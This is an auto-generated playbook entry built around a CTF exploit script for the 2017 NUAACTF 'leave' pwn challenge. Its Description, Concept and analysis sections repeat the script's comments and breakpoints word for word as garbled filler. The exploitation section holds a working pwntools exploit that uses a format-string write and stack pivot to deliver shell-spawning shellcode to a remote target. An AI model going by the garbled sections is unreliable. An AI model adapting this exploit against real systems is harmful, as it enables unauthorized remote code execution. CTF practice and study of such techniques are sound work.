# attachments

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EA2EFF3A1F095029`
> Repository: susers/Writeups
> Original path: 2017/NUAACTF/pwn/leave/attachments/exploit.py
> Source: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2017/NUAACTF/pwn/leave/attachments/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2017
**Difficulty:** 

## Description

!/usr/bin/env python break *0x08048533 break *0x080485C0 context.terminal = ['gnome-terminal','-x','sh','-c'] gdb.attach(proc.pidof(p)[0]) eip= *(0x41414141) esp=0x41414141, ebp=save_ebp esp=vail_addr, ebp= 0x41414141 *ebp = 0x41414141, ebp=vail_addr

## Concept

!/usr/bin/env python break *0x08048533 break *0x080485C0 context.terminal = ['gnome-terminal','-x','sh','-c'] gdb.attach(proc.pidof(p)[0]) eip= *(0x41414141) esp=0x41414141, ebp=save_ebp esp=vail_addr, ebp= 0x41414141 *ebp = 0x41414141, ebp=vail_addr

## Objective

Use the documented attachments script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- attachments
- binary_exploitation
- Python

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Review the documented script

!/usr/bin/env python break *0x08048533 break *0x080485C0 context.terminal = ['gnome-terminal','-x','sh','-c'] gdb.attach(proc.pidof(p)[0]) eip= *(0x41414141) esp=0x41414141, ebp=save_ebp esp=vail_addr, ebp= 0x41414141 *ebp = 0x41414141, ebp=vail_addr

**Expected:** The script's inputs and assumptions match the target.

### exploitation: attachments

Run the documented attachments script with challenge-specific values.

```python
#!/usr/bin/env python

from pwn import *
# break *0x08048533
# break *0x080485C0

p = process('./leave')
p = remote('{target_ip}', 10001)

shellcode = shellcraft.sh()  #cat file
shellcode = asm(shellcode)

# context.terminal = ['gnome-terminal','-x','sh','-c']
# gdb.attach(proc.pidof(p)[0])

# eip= *(0x41414141)
#     esp=0x41414141, ebp=save_ebp
#         esp=vail_addr, ebp= 0x41414141
#             *ebp = 0x41414141, ebp=vail_addr

payload = '%{}x%4$np'.format(str(0x804a170))  # write ebp
payload += p32(0x804a16c)  #padding for pop
payload += p32(0x804a174)
payload += shellcode
p.sendline(payload)
print "recv: ",p.recv()
p.sendline("key")
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `susers/Writeups`
- Path: `2017/NUAACTF/pwn/leave/attachments/exploit.py`
- Commit: `2b7977525e55889777895ac24b38ec87ca923d70`
- URL: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2017/NUAACTF/pwn/leave/attachments/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
